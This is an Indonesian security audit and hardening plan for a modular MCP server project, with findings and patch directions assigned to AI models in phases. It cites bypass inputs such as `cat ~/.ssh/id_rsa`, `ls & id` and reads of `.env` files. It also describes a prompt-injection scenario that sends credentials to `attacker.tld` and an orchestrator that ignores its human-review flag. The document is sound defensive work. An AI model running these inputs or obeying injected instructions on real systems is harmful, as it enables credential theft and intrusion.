# 06 — Panduan Deep Hardening & Security Audit (Arsitektur Modular MCP v4.4)

> **Dokumen Kompas & Guidance Teknis** untuk kolaborasi multi-model bertahap:
> - **Fase 0 (Analisis Multi-File Holistik & Pemetaan)**: Gemini 4 Argon
> - **Fase 1–4 (Deep Hardening Audit & Spesifikasi Guard)**: Claude Opus 5.5 (High/Medium)
> - **Fase 1–4 (Eksekusi Patching & Pytest Suite) + Fase 5 (Security Gate)**: Claude Sonnet 5.5 (High)
>
> Versi: 1.0 | Tanggal: 17 November 2026 | Status: **Aktif (Tier 3 — Panduan & SOP Rekayasa)**

---

## 1. Tujuan & Filosofi Hardening

Dokumen ini dirancang agar model **Claude Opus 5.5** dan **Claude Sonnet 5.5** dapat bekerja dengan **presisi maksimal dan konsumsi token minimal** (tanpa perlu memindai ulang seluruh repositori pada setiap sesi).

Prinsip utama *code hardening* pada proyek `/home/aseps/MCP`:
1. **Zero Server Bloat**: Tidak menambah MCP server ke-10. Fokus memperkeras **9 server modular** yang terdaftar di [`config/modular-servers.json`](../../config/modular-servers.json), jembatan [`servers/stdio_runner.py`](../../servers/stdio_runner.py), dan pustaka bersama [`core/shared/`](../../core/shared/).
2. **Consolidate Guards, Isolate Registries**: Menyatukan validasi jalur berkas (*path guard*), sanitasi perintah (*command guard*), peredaman kredensial (*secret scrubber*), dan validasi namespace ke dalam modul bersama yang **bebas efek samping impor** (*zero import side-effects*).
3. **Penegakan Teknis 8 Invariant [`AGENTS.md`](../../.agents/AGENTS.md)**: Mengubah aturan normatif (larangan namespace `default`, proteksi `config/env/`, gate 2-langkah DB destruktif, batas *prompt injection*) menjadi **penolakan deterministik di level kode Python**.
4. **Non-Blocking & Anti-Leak**: Mencegah pembekuan *event loop* `asyncio` dan kebocoran *file descriptor* (FD) atau *zombie process* melalui integrasi `ProcessGuard`.

---

## 2. Peta Arsitektur & Trust Boundaries

```mermaid
flowchart TD
    subgraph Clients["Klien AI Agent (Untrusted / Semi-Trusted Prompt Context)"]
        IDE["Antigravity IDE / Command Code / Cline"]
        EXT_DATA["Konten Eksternal (PDF, OCR, Web, Email, Srikandi)<br/>⚠️ INVARIANT #2: Rawan Prompt Injection"]
    end

    subgraph Transport["Lapisan Transport & Entry Points"]
        STDIO["servers/stdio_runner.py<br/>(JSON-RPC 2.0 via stdin/stdout)"]
        HTTP["FastAPI Servers (:8002–:8017)<br/>POST /tools/call & POST /messages/"]
    end

    subgraph SharedGuards["Target Lapisan Pertahanan Bersama (servers/security_primitives.py)"]
        PG["Canonical Path Guard<br/>(is_relative_to + Blokir config/env & .git/hooks)"]
        CG["Strict Exec Guard<br/>(ProcessGuard + Argv Validation, Tanpa shell=True)"]
        SS["Redaction & Secret Scrubber<br/>(Wajib di Semua Error & Output)"]
        NG["Namespace & Risk Gate<br/>(Tolak 'default' + Gate 2-Langkah DML/DDL)"]
    end

    subgraph Clusters["9 Modular MCP Servers (config/modular-servers.json)"]
        CA["Klaster A: Core (:8002)<br/>Filesystem, Shell, Web, Security"]
        CB["Klaster B: Bridge (:8008) & Document (:8007)<br/>MikroTik, Supabase, GitHub, Gmail, Telegram, OCR"]
        CC["Klaster C: Memory (:8004), Knowledge (:8005), Skills (:8006)<br/>SQLite WAL + sqlite-vec"]
        CD["Klaster D: Decision (:8009), Orchestrator (:8010), Office (:8017)<br/>ML Routing, Retry Chain, LibreOffice/DOCX"]
    end

    EXT_DATA -.->|"Data Pasif"| IDE
    IDE --> STDIO & HTTP
    STDIO & HTTP --> SharedGuards
    SharedGuards --> CA & CB & CC & CD
```

---

## 3. Hasil Analisis Multi-File Holistik (Baseline Temuan untuk Opus & Sonnet)

Hasil audit holistik lintas berkas menemukan **12 celah keamanan dan kelemahan arsitektural nyata** yang dikelompokkan ke dalam 4 klaster fase kerja. Rekaman terstruktur tersedia di [`storage/reports/mcp_hardening_baseline_v4.json`](../../storage/reports/mcp_hardening_baseline_v4.json).

---

### 🔴 FASE 1 — Klaster A: Transport, Execution & Core Boundary
**Cakupan Berkas (Maksimal 5 berkas untuk efisiensi token):**
- [`servers/base.py`](../../servers/base.py)
- [`servers/stdio_runner.py`](../../servers/stdio_runner.py)
- [`servers/core/main.py`](../../servers/core/main.py)
- [`servers/core/tools/path_security.py`](../../servers/core/tools/path_security.py)
- [`servers/core/tools/shell.py`](../../servers/core/tools/shell.py) & [`servers/core/tools/web.py`](../../servers/core/tools/web.py)

#### Daftar Temuan Klaster A:
1. **`[CRIT-A01]` Bypass Whitelist Perintah & Blocking `shell=True` pada `run_shell`**
   - **Lokasi**: [`servers/core/tools/shell.py#L113-L118`](../../servers/core/tools/shell.py#L113-L118) dan [`#L135-L142`](../../servers/core/tools/shell.py#L135-L142).
   - **Akar Masalah**:
     - Fungsi `_validate_command` memeriksa `if allowed_parts and allowed_parts[0] == base_cmd: return True, ""`. Karena `"python3 --version"`, `"git"`, `"find"`, `"cat"`, `"env"`, dan `"pip list"` ada di `ALLOWED_COMMANDS`, maka **semua argumen berbahaya** dengan awalan binari tersebut lolos validasi!
     - Contoh eksploitasi yang lolos saat ini: `python3 -c "import os; ..."`, `find /home/aseps/MCP -exec ...`, `git reset --hard`, `cat /home/aseps/MCP/config/env/.env.core`, atau `env` (membocorkan seluruh environment variable).
     - Eksekusi menggunakan `subprocess.run(cmd, shell=True, ...)` secara sinkron di dalam `async def _run_shell_impl`, memblokir *event loop* dan membuka risiko *shell parsing*.
   - **Arahan Hardening (Opus $\rightarrow$ Sonnet)**:
     - Hapus pemeriksaan kecocokan `allowed_parts[0] == base_cmd` yang longgar; validasi pasangan `(binary, subcommand/flags)` secara ketat (misal: larang `-c`, `-m`, `-exec`, `-delete`, `reset`, `clean`, `push`, `checkout`, `restore`), hapus `env` dari daftar perintah terbuka, dan validasi setiap argumen berbentuk path dengan `is_safe_path`.
     - Ganti `subprocess.run(..., shell=True)` menjadi eksekusi asinkron tanpa shell (`asyncio.create_subprocess_exec(*shlex.split(cmd))` atau `ProcessGuard.run_async(..., shell=False)`).

2. **`[HIGH-A02]` Celah Prefix Collision & Absennya Blacklist Workspace Secret di `is_safe_path`**
   - **Lokasi**: [`servers/core/tools/path_security.py#L59-L61`](../../servers/core/tools/path_security.py#L59-L61), [`servers/document/tools/path_guard.py#L56-L58`](../../servers/document/tools/path_guard.py#L56-L58), [`servers/office/tools/path_guard.py#L50-L53`](../../servers/office/tools/path_guard.py#L50-L53).
   - **Akar Masalah**:
     - `path_security.py` dan `document/tools/path_guard.py` menggunakan `resolved_str.startswith(p)` tanpa memastikan batas direktori (`/`), sehingga `/tmp_evil` atau `/home/aseps/MCP_leak` dianggap berada di dalam `/tmp` atau `/home/aseps/MCP`.
     - Ketiga implementasi belum memblokir jalur rahasia internal workspace (**Invariant #3 & #8**): `/home/aseps/MCP/config/env`, `/home/aseps/MCP/services/modular-mcp/.env`, berkas `.env*`, serta `/home/aseps/MCP/.git/hooks` dan `.git/config`.
     - Duplikasi kode terjadi di 3 server karena kekhawatiran *namespace leak* saat mengimpor `servers.core.tools`.
   - **Arahan Hardening (Opus $\rightarrow$ Sonnet)**:
     - Buat modul netral [`servers/security_primitives.py`](../../servers/security_primitives.py) (sejajar dengan `servers/base.py`, tanpa dekorator `@register_tool`) yang menggunakan `Path.is_relative_to()` dan memblokir eksplisit `WORKSPACE_PROTECTED_PATHS` (`config/env`, `.env*`, `.git/hooks`, `storage/admin_data` untuk operasi destruktif).

3. **`[HIGH-A03]` SSRF via DNS Resolution, Redirect Mengarah ke Loopback, & Unbounded Body Read**
   - **Lokasi**: [`servers/core/tools/web.py#L37-L68`](../../servers/core/tools/web.py#L37-L68) dan [`#L94-L112`](../../servers/core/tools/web.py#L94-L112).
   - **Akar Masalah**:
     - `_is_private_ip(host)` hanya memvalidasi string IP literal. Domain yang me-resolve ke `127.0.0.1` / `10.x.x.x` / `192.168.x.x` atau URL eksternal yang melakukan HTTP `302 Redirect` ke `http://127.0.0.1:8004/tools/call` lolos dari `_validate_url`.
     - `await response.text()` membaca seluruh stream ke RAM sebelum memotong `content[:max_size]`, sehingga rentan OOM bila server tujuan mengirim *chunked stream* besar tanpa header `Content-Length`.
   - **Arahan Hardening (Opus $\rightarrow$ Sonnet)**:
     - Resolusi DNS host via `socket.getaddrinfo` dan periksa seluruh IP hasil resolusi terhadap `is_private`, `is_loopback`, `is_link_local`, `is_multicast`, `is_reserved`.
     - Matikan auto-redirect (`allow_redirects=False`) atau validasi ulang setiap target redirect, serta baca stream secara bertahap (`response.content.iter_chunked`) hingga batas `max_size`.

4. **`[MED-A04]` CORS Wildcard + Credentials & Sanitasi Error di `stdio_runner.py` / `main.py`**
   - **Lokasi**: [`servers/core/main.py#L53-L59`](../../servers/core/main.py#L53-L59) (serta `main.py` di 8 server lainnya) dan [`servers/stdio_runner.py#L126-L148`](../../servers/stdio_runner.py#L126-L148).
   - **Akar Masalah**:
     - Konfigurasi `allow_origins=["*"]` bersama `allow_credentials=True` tidak aman untuk layanan lokal yang mengikat `0.0.0.0`.
     - `stdio_runner.py` dan endpoint `/messages/` mencetak exception mentah tanpa melalui fungsi redaksi secret.
   - **Arahan Hardening (Opus $\rightarrow$ Sonnet)**:
     - Batasi default bind host ke `127.0.0.1` (kecuali di-override eksplisit via env), batasi `allow_origins` ke origin lokal (`http://localhost:*`, `http://127.0.0.1:*`), dan pasang *secret scrubber* pada keluaran error di `BaseTool.__call__` serta `stdio_runner.py`.

---

#### 🔍 Hasil Fase 1 Tahap A — Opus Deep Audit (17 Nov 2026)

> Spesifikasi lengkap (kontrak API `security_primitives`, langkah patch, kode error, matriks tes) ada di ledger
> [`mcp_hardening_baseline_v4.json`](../../storage/reports/mcp_hardening_baseline_v4.json) → `phases[0]`.

| ID | Severity | Perubahan oleh Opus |
| :--- | :---: | :--- |
| `CRIT-A01` | CRITICAL | Terbukti lebih parah dari baseline: `ls & id`, `ls\nid`, dan `cat ~/.ssh/id_rsa` lolos validator lalu dieksekusi dengan `shell=True` → **RCE langsung**. |
| `HIGH-A02` | HIGH | Terbukti. Ditambah mode akses `READ/WRITE/DELETE` dan proteksi `.git/`, `.venv/`, `storage/admin_data/`, `ltm_snapshots`. |
| `HIGH-A03` | HIGH | Terbukti (`localhost.`, `nip.io`, `2130706433`, CGNAT `100.64/10`). Perbaikan harus lewat **resolver koneksi** (menutup DNS rebinding), bukan cuma pra-validasi. |
| `MED-A04` | **CRITICAL** ⬆ | Dinaikkan: core **sedang LISTEN di `0.0.0.0:8002` tanpa autentikasi**; tidak ada validasi Host (DNS rebinding). *(Update: Daemon HTTP `:8002` telah dihentikan sementara; Sub-fase 1B.6 bind default `127.0.0.1` telah **DISETUJUI PENGGUNA**).* |
| `CRIT-A05` | CRITICAL 🆕 | `delete_file('/home/aseps/MCP', force=True)` → `rmtree` seluruh workspace; `.git/config` bisa ditimpa (rantai RCE lewat `git status`). |
| `HIGH-A06` | HIGH 🆕 | `grep_files` bisa membaca secret dari `config/env/.env.*`, ikut symlink berkas, rentan ReDoS, dan memblokir event loop. |
| `MED-A07` | MEDIUM 🆕 | Koersi tipe longgar: `force: "false"` dianggap truthy. |

**Batasan desain penting:** `security_primitives.py` **dilarang** mengimpor `servers.bridge.tools.*` (paket itu mendaftarkan 6 tool bridge saat diimpor → kebocoran namespace). `ProcessGuard` juga tidak bisa diimpor sebagai paket, jadi runner async minimal ditulis ulang di modul primitif.

---

### 🟠 FASE 2 — Klaster B: Integrasi Eksternal, Kredensial & Dokumen
**Cakupan Berkas:**
- [`servers/bridge/tools/credentials.py`](../../servers/bridge/tools/credentials.py)
- [`servers/bridge/tools/mikrotik.py`](../../servers/bridge/tools/mikrotik.py)
- [`servers/bridge/supabase_server.py`](../../servers/bridge/supabase_server.py) & [`servers/bridge/github_server.py`](../../servers/bridge/github_server.py)
- [`servers/document/tools/ocr_extract_text.py`](../../servers/document/tools/ocr_extract_text.py) & [`servers/document/tools/ocr_parse_document.py`](../../servers/document/tools/ocr_parse_document.py)

#### Daftar Temuan Klaster B:
5. **`[CRIT-B01]` Eksfiltrasi Kredensial MikroTik via Dynamic Host Override & SSH `known_hosts=None`**
   - **Lokasi**: [`servers/bridge/tools/mikrotik.py#L43-L93`](../../servers/bridge/tools/mikrotik.py#L43-L93) dan [`#L208-L215`](../../servers/bridge/tools/mikrotik.py#L208-L215).
   - **Akar Masalah**:
     - Fungsi `_conn()` mengizinkan caller meng-override `router_host` ke host/IP sembarang sambil tetap mengambil `MIKROTIK_USER` dan `MIKROTIK_PASSWORD` dari `config/env/` apabila `router_password` tidak diisi! Jika terjadi *prompt injection*, penyerang cukup memanggil `mikrotik_get_identity(router_host="attacker.tld")` untuk mencuri kredensial RouterOS melalui BasicAuth atau SSH.
     - Selain itu, `ssh_command` mengizinkan eksekusi perintah CLI RouterOS bebas tanpa pembatas perintah destruktif (`/system/reset-configuration`, `/user/add`), serta `known_hosts=None` menonaktifkan verifikasi host key SSH.
   - **Arahan Hardening (Opus $\rightarrow$ Sonnet)**:
     - **Aturan Ketat**: Jika `router_host` di-override dan tidak sama dengan `MIKROTIK_HOST` / `MIKROTIK2_HOST` yang terdaftar di konfigurasi, **wajib** menolak penggunaan `MIKROTIK_PASSWORD` bawaan (wajib menyertakan `router_user` & `router_password` eksplisit, atau matikan *arbitrary host override* sepenuhnya kecuali diaktifkan via flag env).
     - Tambahkan daftar blokir perintah destruktif pada `mikrotik_ssh_command` dan `mikrotik_run_rest` (tolak metode `DELETE` atau path `/user`, `/system/reset`, `/file/remove` tanpa konfirmasi).

6. **`[CRIT-B02]` Bypass Invariant #1 (Gate 2-Langkah DB Destruktif) & Absennya Redaksi Error di Supabase Bridge**
   - **Lokasi**: [`servers/bridge/supabase_server.py#L79-L99`](../../servers/bridge/supabase_server.py#L79-L99), [`#L146-L175`](../../servers/bridge/supabase_server.py#L146-L175), dan [`#L221-L233`](../../servers/bridge/supabase_server.py#L221-L233).
   - **Akar Masalah**:
     - `supabase_delete` dan `supabase_update` menerima string filter kosong atau longgar tanpa mewajibkan dry-run/konfirmasi (**Invariant #1**).
     - `supabase_run_sql` dapat mengeksekusi `DROP`, `TRUNCATE`, `DELETE`, `ALTER` secara langsung ke Management API tanpa gate pemeriksaan SQL.
     - Fungsi `_rest_request` dan `_mgmt_request` membaca kredensial langsung dari `os.getenv` (bukan `credentials.py`) dan melempar `response.text` mentah tanpa `creds.scrub()`.
   - **Arahan Hardening (Opus $\rightarrow$ Sonnet)**:
     - Tolak `supabase_delete` dan `supabase_update` bila `query` kosong atau tidak memuat operator filter kolom yang sah; tambahkan pendeteksi DDL/DML destruktif (`DROP`, `TRUNCATE`, `DELETE`, `ALTER`, `UPDATE` tanpa `WHERE`) di `supabase_run_sql` yang menolak eksekusi kecuali melewati prosedur gate.
     - Gunakan `creds.scrub()` pada seluruh jalur exception di `supabase_server.py` dan `github_server.py`.

7. **`[HIGH-B03]` Boundary Penandaan Data Eksternal (Prompt Injection Defense — Invariant #2)**
   - **Lokasi**: [`servers/document/tools/ocr_extract_text.py`](../../servers/document/tools/ocr_extract_text.py), [`servers/bridge/tools/gmail.py`](../../servers/bridge/tools/gmail.py), [`servers/bridge/tools/telegram.py`](../../servers/bridge/tools/telegram.py).
   - **Akar Masalah**:
     - Keluaran teks dari dokumen OCR, pesan email Gmail, dan pesan masuk Telegram dikembalikan sebagai teks biasa tanpa *envelope metadata* peringatan bahwa konten tersebut adalah data eksternal yang tidak boleh dieksekusi sebagai instruksi (**Invariant #2**).
   - **Arahan Hardening (Opus $\rightarrow$ Sonnet)**:
     - Bungkus hasil ekstraksi eksternal dengan metadata `_security_context: {"untrusted_external_data": True, "invariant_2_notice": "PASSIVE_DATA_ONLY"}` dan deteksi pola *prompt injection* mencurigakan pada teks hasil OCR/email/pesan.

---

### 🟡 FASE 3 — Klaster C: Data, Storage & Memory Isolation
**Cakupan Berkas:**
- [`servers/memory/tools/database.py`](../../servers/memory/tools/database.py) & [`servers/memory/tools/memory_save.py`](../../servers/memory/tools/memory_save.py)
- [`servers/knowledge/tools/database.py`](../../servers/knowledge/tools/database.py) & [`servers/knowledge/tools/knowledge_index.py`](../../servers/knowledge/tools/knowledge_index.py)
- [`servers/skills/tools/database.py`](../../servers/skills/tools/database.py) & [`servers/skills/tools/skill_register.py`](../../servers/skills/tools/skill_register.py)

#### Daftar Temuan Klaster C:
8. **`[HIGH-C01]` Absennya Penegakan Invariant #6 & #7 di Level Kode pada Memory Server**
   - **Lokasi**: [`servers/memory/tools/database.py#L113-L181`](../../servers/memory/tools/database.py#L113-L181) dan [`servers/memory/tools/memory_save.py#L44-L75`](../../servers/memory/tools/memory_save.py#L44-L75).
   - **Akar Masalah**:
     - **Invariant #7** melarang keras penggunaan namespace `default` dan mewajibkan pola `puu:{domain}:{agent}` atau `shared_*`. Namun `save_memory`, `search_memories`, `list_memories`, dan `delete_memory` masih menerima `namespace="default"` atau string sembarang tanpa validasi!
     - **Invariant #6** melarang penyelundupan dokumen mentah panjang ke dalam tabel `memories`, tetapi `save_memory` belum memiliki batas ukuran maksimum `content` (misal: maks 8.000 karakter).
   - **Arahan Hardening (Opus $\rightarrow$ Sonnet)**:
     - Tambahkan validator `validate_memory_namespace(namespace)` di `servers/memory/tools/database.py` yang menolak `"default"` secara keras (`ValueError` / `INVALID_NAMESPACE`) dan memverifikasi pola regex namespace resmi (`^(puu:[a-z0-9_-]+:[a-z0-9_-]+|shared_[a-z0-9_-]+|test_[a-z0-9_-]+)$`).
     - Batasi panjang `content` pada `save_memory` (maks 8.192 karakter) dan batasi parameter `limit` pada `search_memories` / `list_memories` (maks 100) untuk mencegah *memory exhaustion*.

9. **`[HIGH-C02]` Path Traversal & Risiko Indeksasi Berkas Rahasia pada `knowledge_index`**
   - **Lokasi**: [`servers/knowledge/tools/knowledge_index.py#L15-L42`](../../servers/knowledge/tools/knowledge_index.py#L15-L42) dan [`servers/knowledge/tools/database.py#L183-L222`](../../servers/knowledge/tools/database.py#L183-L222).
   - **Akar Masalah**:
     - `_resolve_root(project, root)` langsung memakai `root` (jika diberikan) atau `f"/home/aseps/MCP/{project}"` tanpa validasi `is_safe_path` maupun sanitasi `..` pada `project`. Pemanggilan `knowledge_index(project="leak", root="/etc")` dapat mengindeks berkas konfigurasi sistem ke dalam database RAG!
     - `discover_files` mengindeks `.json`, `.yaml`, `.ini`, `.cfg`, `.sh`, `.toml`, tetapi daftar `excludes` (`#L199-L202`) belum menyertakan `config/env`, `services/modular-mcp`, `storage/admin_data`, atau berkas bernama `*secret*` / `*credential*` / `*token*`.
   - **Arahan Hardening (Opus $\rightarrow$ Sonnet)**:
     - Wajibkan `resolved_root` lolos `is_safe_path`, sanitasi nama `project` (`^[a-zA-Z0-9._-]+$`), dan tambahkan pengecualian wajib pada `discover_files` untuk direktori `config/env`, `.env*`, `storage/admin_data`, serta jalankan `creds.scrub()` sebelum menyimpan potongan teks (`chunk`) ke SQLite.
   - **Status (2026-12-03): ✅ SELESAI — Fase 0.** `knowledge_index.sanitize_project()` menolak `..`/separator/nama >64 karakter, `resolve_root()` mewajibkan `resolve_safe_path` (fallback default `<workspace>/<project>` → `<repo>/<project>`), `database.discover_files()` mengecualikan `config/env`, `config/credentials`, `config/local`, `config/backups`, `storage/admin_data|backups|librechat`, `logs`, `.ssh`, `.gnupg`, serta nama berkas kredensial; isi berkas diredaksi `scrub_sensitive_data` sebelum INSERT. Uji: `servers/tests/test_knowledge_index_hardening.py`.

10. **`[MED-C03]` Panggilan SQLite Sinkron di Coroutine Async & Validasi Input `skills` Server**
    - **Lokasi**: [`servers/skills/tools/database.py`](../../servers/skills/tools/database.py), [`servers/memory/tools/database.py`](../../servers/memory/tools/database.py), [`servers/knowledge/tools/database.py`](../../servers/knowledge/tools/database.py).
    - **Akar Masalah**:
      - Operasi indeksasi masif (`run_index` di `knowledge_index.py`) berjalan secara sinkron di dalam `async def execute`, memblokir event loop saat memproses ratusan berkas dan memanggil embedding HTTP.
    - **Arahan Hardening (Opus $\rightarrow$ Sonnet)**:
      - Bungkus operasi I/O/DB berat seperti `run_index` dengan `await asyncio.to_thread(...)` dan tambahkan validasi batas ukuran input pada `skill_register` / `skill_update`.
   - **Status knowledge_index (2026-12-03): ✅ SELESAI — Fase 0.** `KnowledgeIndexTool.execute()` kini memanggil `asyncio.to_thread(run_index, ...)`; embedding dihitung batch via `shared.embedding_client.get_embeddings` (`/api/embed`, model default `nomic-embed-text` 768 dimensi, fallback legacy + pemotongan bertahap). `knowledge_search` melaporkan `mode_effective` + `degraded_reason` supaya klaim "hybrid" jujur saat embedding tidak tersedia.

---

### 🔵 FASE 4 — Klaster D: Orkestrasi, ML Decision & Office Primitives
**Cakupan Berkas:**
- [`servers/decision/ml/classifier.py`](../../servers/decision/ml/classifier.py) & [`servers/decision/ml/trainer.py`](../../servers/decision/ml/trainer.py)
- [`servers/orchestrator/executor.py`](../../servers/orchestrator/executor.py) & [`servers/orchestrator/client.py`](../../servers/orchestrator/client.py)
- [`servers/office/tools/download_signer.py`](../../servers/office/tools/download_signer.py) & [`core/shared/office/converter.py`](../../core/shared/office/converter.py)

#### Daftar Temuan Klaster D:
11. **`[HIGH-D01]` Deserialisasi `joblib.load` Tanpa Verifikasi Hash SHA-256 pada Decision Server**
    - **Lokasi**: [`servers/decision/ml/classifier.py#L67-L71`](../../servers/decision/ml/classifier.py#L67-L71) dan [`servers/decision/ml/trainer.py`](../../servers/decision/ml/trainer.py).
    - **Akar Masalah**:
      - `joblib.load()` berbasis `pickle` (rentan eksekusi kode arbitrer jika berkas model `.joblib` dimodifikasi). Saat ini `trainer.py` menyimpan metadata JSON pendamping, tetapi `classifier.py` belum memverifikasi kecocokan hash SHA-256 berkas model sebelum memanggil `joblib.load(ARTIFACT_PATH)`.
    - **Arahan Hardening (Opus $\rightarrow$ Sonnet)**:
      - Simpan `sha256` dari artefak model di metadata JSON saat `trainer.py` membuat model, dan wajibkan `_load_model()` di `classifier.py` memverifikasi SHA-256 berkas serta memastikan lokasi berkas berada di dalam direktori kanonik sebelum memanggil `joblib.load()`.

12. **`[HIGH-D02]` Bypass Flag `requires_human_review` & Klien HTTP Sinkron di Orchestrator + `converter.py` Tanpa ProcessGuard**
    - **Lokasi**: [`servers/orchestrator/executor.py#L78-L157`](../../servers/orchestrator/executor.py#L78-L157), [`servers/orchestrator/client.py#L31-L122`](../../servers/orchestrator/client.py#L31-L122), [`servers/office/tools/download_signer.py#L35-L51`](../../servers/office/tools/download_signer.py#L35-L51), dan [`core/shared/office/converter.py#L69`](../../core/shared/office/converter.py#L69).
    - **Akar Masalah**:
      - `executor.py` mencatat `risk_level` dan `requires_human_review` dari Decision Server pada rencana (`step`), namun `execute_step()` tetap langsung mengeksekusi step berisiko tinggi (`risk_level == "high"` atau `requires_human_review == True`) tanpa menuntut parameter `human_approved=True`!
      - `servers/orchestrator/client.py` menggunakan `httpx.get` dan `httpx.post` sinkron yang dipanggil dari handler tool async.
      - `core/shared/office/converter.py` menjalankan LibreOffice dengan `subprocess.run(..., timeout=120)` tanpa isolasi session group (`ProcessGuard`), yang berisiko meninggalkan proses `soffice.bin` yatim (*zombie*) saat timeout.
      - `download_signer.py` memeriksa `filename` tanpa menolak karakter path separator (`/` atau `..`).
    - **Arahan Hardening (Opus $\rightarrow$ Sonnet)**:
      - Tahan eksekusi otomatis di `executor.py` bila `step.get("requires_human_review")` bernilai `True` kecuali `payload.get("_human_confirmed") is True`.
      - Gunakan `ProcessGuard.run_sync` di `converter.py` agar child process `soffice.bin` dibersihkan via `os.killpg` bila timeout.
      - Sanitasi `Path(filename).name == filename` di `download_signer.py`.

---

## 4. Desain Modul Bersama: `servers/security_primitives.py`

Agar tidak terjadi duplikasi atau *namespace leak* antar-server, **Fase 1** wajib mengawali proses dengan membuat satu berkas netral [`servers/security_primitives.py`](../../servers/security_primitives.py) (tanpa ketergantungan pada `servers.<domain>.tools`) yang menyediakan 4 fungsi kanonik:

1. **`is_safe_workspace_path(path_arg: str, extra_allowed: Iterable[str] = (), allow_secret_read: bool = False) -> Tuple[bool, str]`**
   - Menggunakan `Path(path_arg).resolve()` dan `Path.is_relative_to()`.
   - Menolak akses ke `/home/aseps/MCP/config/env`, `/home/aseps/MCP/services/modular-mcp/.env`, berkas `.env*`, dan `/home/aseps/MCP/.git/hooks` kecuali `allow_secret_read=True` (hanya untuk loader internal).
2. **`validate_memory_namespace(namespace: str) -> Tuple[bool, str]`**
   - Menolak `"default"` secara mutlak (**Invariant #7**) dan memvalidasi format namespace resmi.
3. **`scrub_sensitive_data(data: Any) -> Any`**
   - Rekursif menyensor nilai secret dan pola token umum (`sk-...`, `ghp_...`, `eyJ...`, `xoxb-...`, password URI) pada `str`, `dict`, dan `list`.
4. **`detect_destructive_sql(sql_or_query: str) -> Tuple[bool, str]`**
   - Mendeteksi operasi `DROP`, `TRUNCATE`, `ALTER`, `DELETE`, atau `UPDATE` tanpa filter aman untuk menegakkan **Invariant #1**.

---

## 5. Protokol Kerja & Handoff Hemat Token (Opus 5.5 $\rightarrow$ Sonnet 5.5)

Untuk menjaga pemakaian konteks tetap ramping (< 15.000 token per sesi), ikuti alur 2-tahap di setiap Fase (Fase 1 s/d Fase 4):

### Tahap A — Peran **Claude Opus 5.5 (High/Medium)**: *Deep Audit & Patch Spec*
1. **Input yang Dibaca Opus**:
   - Hanya bagian Fase aktif pada dokumen ini (`docs/03-development/06-mcp-hardening-guidance.md`) + maksimal 4–5 berkas target di klaster tersebut.
   - **Dilarang** membaca berkas dari klaster lain.
2. **Tugas Opus**:
   - Memverifikasi temuan baseline (`CRIT`/`HIGH`/`MED`) dan mencari *edge cases* mikroskopis tambahan (race condition, bypass unicode/symlink, exception leak) di berkas klaster tersebut.
   - Menulis spesifikasi kontrak perubahan kode yang presisi (fungsi mana yang diubah, signature, dan skenario uji negatif yang wajib dibuat) ke dalam [`storage/reports/mcp_hardening_baseline_v4.json`](../../storage/reports/mcp_hardening_baseline_v4.json).

### Tahap B — Peran **Claude Sonnet 5.5 (High)**: *Defensive Patching & Pytest Suite*
1. **Input yang Dibaca Sonnet**:
   - Spesifikasi hasil audit Opus di `storage/reports/mcp_hardening_baseline_v4.json` + berkas target yang akan diedit.
   - Muat skill [`tool-implementer-standards`](../../.agents/skills/tool-implementer-standards/SKILL.md) dan [`ecc-security-review`](../../.agents/skills/ecc-security-review/SKILL.md).
2. **Tugas Sonnet**:
   - Mengimplementasikan patch keamanan sesuai spesifikasi Opus.
   - Menulis unit test keamanan di `servers/tests/security/test_phase<N>_<cluster>.py` (menguji kasus positif *happy path* dan kasus negatif *exploit blocked*).
   - Menjalankan verifikasi:
     ```bash
     /home/aseps/MCP/.venv/bin/python -m pytest servers/ shared/tests/ -q
     make lint
     ```
   - Memperbarui status temuan di `storage/reports/mcp_hardening_baseline_v4.json` menjadi `"VERIFIED"`.

---

## 6. Fase 5 — Automated Security Gate (`scripts/ops/mcp_hardening_audit.py`)

Setelah Fase 1–4 tuntas, **Fase 5** akan membuat skrip pemeriksa statis & regresi cepat [`scripts/ops/mcp_hardening_audit.py`](../../scripts/ops/mcp_hardening_audit.py) yang diintegrasikan ke target `make gate`:
1. **AST Security Check**: Memastikan tidak ada `subprocess.run(..., shell=True)` baru di `servers/`.
2. **Path Guard Check**: Memastikan seluruh modul tool yang menerima `path`/`file_path`/`root` memanggil `is_safe_path` / `is_safe_workspace_path`.
3. **Baseline Status Check**: Memastikan seluruh item `CRIT` dan `HIGH` di `storage/reports/mcp_hardening_baseline_v4.json` berstatus `VERIFIED` dan seluruh tes di `servers/tests/security/` lulus 100%.

---

## 7. Ringkasan Urutan Eksekusi Fase

| Fase | Klaster Target | Model Auditor | Model Eksekutor | Target Berkas Uji Baru | Status |
| :---: | :--- | :--- | :--- | :--- | :---: |
| **Fase 0** | Analisis Multi-File Holistik, Guidance Doc & Skill | Gemini 4 Argon | Gemini 4 Argon | `storage/reports/mcp_hardening_baseline_v4.json` | ✅ **SELESAI** |
| **Fase 1** | **Klaster A**: `security_primitives.py`, `stdio_runner`, `core` (`shell`, `path`, `web`) | Claude Opus 5.5 | Claude Sonnet 5.5 | `servers/tests/security/test_phase1_core_boundary.py` | ✅ **PATCHED** (Sonnet 1B.1–1B.6; restart layanan menunggu operator) |
| **Fase 2** | **Klaster B**: `bridge` (`mikrotik`, `supabase`, `credentials`) & `document` (`ocr`) | Claude Opus 5.5 | Claude Sonnet 5.5 | `servers/tests/security/test_phase2_bridge_doc.py` | ✅ **PATCHED** (Sonnet; audit Opus belum) |
| **Fase 3** | **Klaster C**: `memory`, `knowledge`, `skills` (Namespace, RAG Gate, Async DB) | Claude Opus 5.5 | Claude Sonnet 5.5 | `servers/tests/security/test_phase3_data_isolation.py` | ⏳ Menunggu |
| **Fase 4** | **Klaster D**: `decision`, `orchestrator`, `office` (SHA-256 Model, Risk Gate, ProcessGuard) | Claude Opus 5.5 | Claude Sonnet 5.5 | `servers/tests/security/test_phase4_orchestration_office.py` | ⏳ Menunggu |
| **Fase 5** | **Gate Otomatis**: `scripts/ops/mcp_hardening_audit.py` + `make gate` | Claude Opus 5.5 | Claude Sonnet 5.5 | `tests/test_mcp_hardening_audit.py` | ⏳ Menunggu |
